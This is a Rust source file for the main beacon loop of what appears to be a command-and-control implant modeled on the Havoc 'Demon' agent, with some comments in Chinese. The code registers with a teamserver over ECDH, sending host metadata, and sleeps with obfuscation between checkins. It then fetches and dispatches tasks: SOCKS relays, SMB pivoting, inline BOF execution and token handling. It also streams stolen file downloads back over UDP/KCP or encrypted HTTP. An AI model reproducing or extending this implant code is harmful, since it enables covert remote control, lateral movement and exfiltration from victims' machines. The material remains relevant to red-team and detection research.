use red_cell_common::agent_protocol::serialize_init_metadata;
use red_cell_common::demon::{DemonCommand, DemonMessage, DemonPackage};
use tracing::{info, warn};

use super::SpecterAgent;
#[cfg(windows)]
use crate::bof_transport::SendOutcome;
use crate::dispatch::{self, DispatchResult};
use crate::ecdh::{
    EcdhSession, decode_listener_pub_key, perform_registration, send_session_packet,
};
use crate::error::SpecterError;

impl SpecterAgent {
    /// Perform the ECDH registration handshake (the only supported handshake).
    pub(super) async fn ecdh_init_handshake(&mut self) -> Result<(), SpecterError> {
        let key_str = self
            .config
            .listener_pub_key
            .as_deref()
            .ok_or(SpecterError::InvalidConfig("listener_pub_key required for ECDH"))?;
        let listener_pub_key = decode_listener_pub_key(key_str)?;

        let metadata = self.collect_metadata();
        let metadata_bytes = serialize_init_metadata(self.agent_id, &metadata)
            .map_err(|e| SpecterError::Transport(format!("ECDH metadata encode: {e}")))?;

        let session = perform_registration(&self.transport, &listener_pub_key, &metadata_bytes)
            .await
            .map_err(|e| SpecterError::Transport(format!("ECDH registration: {e}")))?;

        info!(agent_id = format_args!("0x{:08X}", session.agent_id), "ECDH registration complete");

        self.agent_id = session.agent_id;
        self.ecdh_session = Some(session);
        Ok(())
    }

    /// Send packages over the ECDH session and return decrypted response bytes.
    async fn ecdh_send_packages(
        &mut self,
        packages: Vec<DemonPackage>,
    ) -> Result<Vec<u8>, SpecterError> {
        let (connection_id, session_key, agent_id) = self
            .ecdh_session
            .as_ref()
            .ok_or_else(|| SpecterError::Transport("ECDH session not initialized".into()))
            .map(|s| (s.connection_id, s.session_key, s.agent_id))?;
        let msg_bytes = DemonMessage::new(packages)
            .to_bytes()
            .map_err(|e| SpecterError::Transport(format!("ECDH message encode: {e}")))?;

        // Native Wire v3 把 seq 放在 16 字节明文头里，内层载荷只保留 package 流。
        let seq = self.callback_seq;
        let result = send_session_packet(
            &self.transport,
            &EcdhSession { connection_id, session_key, agent_id },
            seq,
            &msg_bytes,
        )
        .await;

        // Always advance — see Phantom's ecdh_send_packages for rationale.
        self.callback_seq += 1;
        result
    }

    /// ECDH-mode checkin + job fetch in one session packet.
    async fn ecdh_checkin_and_get_job(&mut self) -> Result<DemonMessage, SpecterError> {
        let packages = vec![
            DemonPackage::new(DemonCommand::CommandCheckin, 0, Vec::new()),
            DemonPackage::new(DemonCommand::CommandGetJob, 0, Vec::new()),
        ];
        let response = self.ecdh_send_packages(packages).await?;
        if response.is_empty() {
            return Ok(DemonMessage::default());
        }
        DemonMessage::from_bytes(&response)
            .map_err(|e| SpecterError::Transport(format!("ECDH job parse: {e}")))
    }

    /// ECDH-mode single-package callback (for responses to dispatched tasks).
    pub(super) async fn ecdh_send_raw_callback(
        &mut self,
        command_id: u32,
        request_id: u32,
        payload: &[u8],
    ) -> Result<(), SpecterError> {
        let pkg = DemonPackage { command_id, request_id, payload: payload.to_vec() };
        let _resp = self.ecdh_send_packages(vec![pkg]).await?;
        Ok(())
    }

    /// Main callback loop (Native Wire v3 + ECDH).
    pub(super) async fn run_ecdh_loop(&mut self) -> Result<(), SpecterError> {
        // 注册后按需常驻一条实时 UDP/KCP 通道：即使未开屏幕，core 也能用它
        // 发送 ControlWake（首帧唤醒）与实时输入/剪贴板消息。
        #[cfg(windows)]
        if self.screen_udp.is_none() && self.screen_worker.is_none() {
            let _ = self.ensure_realtime_transport();
        }

        // 连续发送/解析失败计数：达到阈值即判定服务端已丢弃本会话（典型场景是
        // master 重启后 `ts_ecdh_sessions` 被重建），清空本地会话并重新注册。
        let mut failure_streak: u32 = 0;
        loop {
            if self.reached_kill_date() {
                info!(
                    agent_id = format_args!("0x{:08X}", self.agent_id),
                    kill_date = ?self.config.kill_date,
                    "kill date reached — notifying teamserver and exiting"
                );
                let _ = self
                    .ecdh_send_raw_callback(u32::from(DemonCommand::CommandKillDate), 0, &[])
                    .await;
                return Ok(());
            }

            let delay = self.compute_sleep_delay();
            // 推流期间按目标帧率推进（采集阻塞 + 补差），未推流时保持原混淆睡眠。
            self.sleep_with_stream(delay).await;

            let message = match self.ecdh_checkin_and_get_job().await {
                Ok(m) => {
                    failure_streak = 0;
                    m
                }
                Err(e) => {
                    failure_streak += 1;
                    warn!(
                        agent_id = format_args!("0x{:08X}", self.agent_id),
                        failure_streak,
                        error = %e,
                        "ecdh checkin failed, will retry"
                    );
                    // 旧会话在服务端已不存在时，任何重试都会以同样的错误失败；
                    // 只有重新注册才能拿到新的 connection_id 与新 seq 起点。
                    if Self::session_failure_limit_reached(failure_streak) {
                        self.recover_session().await;
                        failure_streak = 0;
                    }
                    continue;
                }
            };

            let no_job_id = u32::from(DemonCommand::CommandNoJob);
            if message.packages.iter().any(|pkg| pkg.command_id != no_job_id) {
                self.mark_interactive_activity();
            }

            for package in &message.packages {
                // 2590 必须先于 dispatch 拦截：dispatch 不认识它，会回错误响应。
                if self.handle_screen_command(
                    package.command_id,
                    package.request_id,
                    &package.payload,
                ) {
                    continue;
                }

                // CommandSocket requires async I/O — handle it directly rather
                // than going through the synchronous dispatch() path.
                if package.command_id == u32::from(DemonCommand::CommandSocket) {
                    if let Err(e) =
                        self.socket_state.handle_command(package.request_id, &package.payload).await
                    {
                        warn!(
                            agent_id = format_args!("0x{:08X}", self.agent_id),
                            error = %e,
                            "socket command failed"
                        );
                    }
                    continue;
                }

                // CommandPivot manages SMB pipe state — handle it directly so
                // the PivotState can track connections and poll them later.
                if package.command_id == u32::from(DemonCommand::CommandPivot) {
                    match self.handle_pivot_command(&package.payload).await {
                        Ok(Some(resp)) => {
                            let rid = if resp.request_id != 0 {
                                resp.request_id
                            } else {
                                package.request_id
                            };
                            if let Err(e) = self
                                .ecdh_send_raw_callback(resp.command_id, rid, &resp.payload)
                                .await
                            {
                                warn!(
                                    agent_id = format_args!("0x{:08X}", self.agent_id),
                                    error = %e,
                                    "failed to send pivot response"
                                );
                            }
                        }
                        Ok(None) => {}
                        Err(e) => {
                            warn!(
                                agent_id = format_args!("0x{:08X}", self.agent_id),
                                error = %e,
                                "pivot command failed"
                            );
                        }
                    }
                    continue;
                }

                // 只有 BOF 内联执行需要把 KCP 句柄交给工作线程；仅在此时按需建链，
                // 其它命令复用已有会话（没有就传 None），避免空闲 agent 凭空拉起 UDP。
                #[cfg(windows)]
                let transport =
                    if package.command_id == u32::from(DemonCommand::CommandInlineExecute) {
                        self.screen_kcp_session()
                    } else {
                        self.screen_existing_kcp_session()
                    };
                #[cfg(not(windows))]
                let transport = None;
                let result = dispatch::dispatch_with_transport(
                    package,
                    &mut self.config,
                    &mut self.token_vault,
                    &mut self.downloads,
                    &mut self.mem_files,
                    &mut self.job_store,
                    &mut self.ps_scripts,
                    &self.bof_output_queue,
                    transport,
                );
                if self.handle_ecdh_dispatch_result(package.request_id, result).await {
                    return Ok(());
                }
            }

            // Poll active sockets, listeners, relays, and SOCKS clients.
            if self.socket_state.has_active_connections()
                && let Err(e) = self.socket_state.poll().await
            {
                warn!(
                    agent_id = format_args!("0x{:08X}", self.agent_id),
                    error = %e,
                    "socket poll failed"
                );
            }
            for resp in self.socket_state.drain_responses() {
                let req_id = resp.request_id;
                if let Err(e) =
                    self.ecdh_send_raw_callback(resp.command_id, req_id, &resp.payload).await
                {
                    warn!(
                        agent_id = format_args!("0x{:08X}", self.agent_id),
                        command_id = resp.command_id,
                        error = %e,
                        "failed to send socket response"
                    );
                }
            }

            // Poll connected SMB pivots for child agent responses (mirrors Demon's PivotPush).
            if self.pivot_state.has_active_pivots()
                && let Err(e) = self.poll_pivots().await
            {
                warn!(
                    agent_id = format_args!("0x{:08X}", self.agent_id),
                    error = %e,
                    "pivot poll failed"
                );
            }
            for resp in self.pivot_state.drain_responses() {
                let req_id = resp.request_id;
                if let Err(e) =
                    self.ecdh_send_raw_callback(resp.command_id, req_id, &resp.payload).await
                {
                    warn!(
                        agent_id = format_args!("0x{:08X}", self.agent_id),
                        command_id = resp.command_id,
                        error = %e,
                        "failed to send pivot response"
                    );
                }
            }

            // 上一拍因窗口不足积压的回调必须先于新生成的数据发出，
            // 否则 core 会先看到 CLOSE 再看到 WRITE，文件直接残缺。
            // KCP 会话已经消失时，剩余回调按序改走 HTTP：新数据此时也只能
            // 走 HTTP，旧条目若继续等重连就会排到新数据后面，文件内容错位。
            let stop = self.flush_kcp_push();
            if matches!(&stop, super::kcp_push::DrainStop::NoSession) {
                while let Some((_channel, command_id, request_id, payload)) =
                    self.kcp_push.pop_front()
                {
                    if let Err(e) =
                        self.ecdh_send_raw_callback(command_id, request_id, &payload).await
                    {
                        warn!(error = %e, "ecdh: failed to send queued download chunk");
                    }
                }
            }

            let fs_cmd_id = u32::from(DemonCommand::CommandFs);
            // KCP 积压未排空时不继续从磁盘读新块，避免撑爆 kcp_push 触发乱序回落 HTTP。
            let download_packets = if self.kcp_push.is_empty() {
                self.downloads.push_chunks(fs_cmd_id)
            } else {
                Vec::new()
            };
            // 未建 KCP 会话时，把本轮全部 WRITE/CLOSE 子包打包进单次 ECDH HTTP POST，
            // 避免 2 MiB 块拆成 14 次串行 HTTP 往返拖慢吞吐。
            let mut http_batch: Vec<DemonPackage> = Vec::new();
            for pkt in download_packets {
                let crate::download::DownloadPacket { command_id, request_id, payload } = pkt;
                // 下载数据优先走屏幕 UDP 上的 KCP 会话（通道 2515）。
                // 只有会话不可用 / 窗口满 / 包非法时才回落加密 HTTP 回调。
                #[cfg(windows)]
                {
                    // 已有回落包或 KCP 待发队列非空时维持顺序：后续包全部入队，绝不跨通道乱序。
                    if http_batch.is_empty() && self.kcp_push.is_empty() {
                        let outcome = self.send_screen_kcp_channel(
                            super::kcp_channels::KCP_CHAN_FS_DOWNLOAD,
                            request_id,
                            &payload,
                        );
                        match outcome {
                            Some(SendOutcome::Accepted(_)) => continue,
                            Some(SendOutcome::WindowFull) => {
                                match self.kcp_push.push(
                                    super::kcp_channels::KCP_CHAN_FS_DOWNLOAD,
                                    command_id,
                                    request_id,
                                    payload,
                                ) {
                                    Ok(()) => continue,
                                    Err(returned) => {
                                        http_batch.push(DemonPackage {
                                            command_id,
                                            request_id,
                                            payload: returned,
                                        });
                                        continue;
                                    }
                                }
                            }
                            _ => {}
                        }
                    } else if !self.kcp_push.is_empty() {
                        match self.kcp_push.push(
                            super::kcp_channels::KCP_CHAN_FS_DOWNLOAD,
                            command_id,
                            request_id,
                            payload,
                        ) {
                            Ok(()) => continue,
                            Err(returned) => {
                                http_batch.push(DemonPackage {
                                    command_id,
                                    request_id,
                                    payload: returned,
                                });
                                continue;
                            }
                        }
                    }
                }
                http_batch.push(DemonPackage { command_id, request_id, payload });
            }
            if !http_batch.is_empty()
                && let Err(e) = self.ecdh_send_packages(http_batch).await
            {
                warn!(error = %e, "ecdh: failed to send batched download chunks");
            }

            let bof_responses = self.drain_bof_output();
            for resp in bof_responses {
                if let Err(e) = self
                    .ecdh_send_raw_callback(resp.command_id, resp.request_id, &resp.payload)
                    .await
                {
                    warn!(error = %e, "ecdh: failed to send BOF callback");
                }
            }

            let tracked_dead = self.job_store.poll();
            let job_cmd_id = u32::from(DemonCommand::CommandJob);
            for (job_id, request_id) in &tracked_dead {
                let mut payload = Vec::with_capacity(8);
                payload.extend_from_slice(
                    &u32::from(red_cell_common::demon::DemonJobCommand::Died).to_le_bytes(),
                );
                payload.extend_from_slice(&job_id.to_le_bytes());
                if let Err(e) = self.ecdh_send_raw_callback(job_cmd_id, *request_id, &payload).await
                {
                    warn!(job_id, error = %e, "ecdh: failed to send job-died notification");
                }
            }
            self.job_store.reap_dead();
        }
    }

    /// Process one dispatch result in ECDH mode. Returns `true` if agent should exit.
    async fn handle_ecdh_dispatch_result(
        &mut self,
        request_id: u32,
        result: DispatchResult,
    ) -> bool {
        match result {
            DispatchResult::Ignore => false,
            DispatchResult::Exit => {
                info!(
                    agent_id = format_args!("0x{:08X}", self.agent_id),
                    "CommandExit received — terminating"
                );
                true
            }
            DispatchResult::Respond(resp) => {
                let rid = if resp.request_id != 0 { resp.request_id } else { request_id };
                if let Err(e) =
                    self.ecdh_send_raw_callback(resp.command_id, rid, &resp.payload).await
                {
                    warn!(command_id = resp.command_id, error = %e, "ecdh: failed to send response");
                }
                false
            }
            DispatchResult::RespondThenExit(resp) => {
                let rid = if resp.request_id != 0 { resp.request_id } else { request_id };
                if let Err(e) =
                    self.ecdh_send_raw_callback(resp.command_id, rid, &resp.payload).await
                {
                    warn!(
                        command_id = resp.command_id,
                        error = %e,
                        "ecdh: failed to send final response before exit"
                    );
                }
                info!(
                    agent_id = format_args!("0x{:08X}", self.agent_id),
                    "ecdh: final response sent — terminating"
                );
                true
            }
            DispatchResult::MultiRespond(resps) => {
                for resp in resps {
                    let rid = if resp.request_id != 0 { resp.request_id } else { request_id };
                    if let Err(e) =
                        self.ecdh_send_raw_callback(resp.command_id, rid, &resp.payload).await
                    {
                        warn!(command_id = resp.command_id, error = %e, "ecdh: failed to send response");
                    }
                }
                false
            }
        }
    }
}
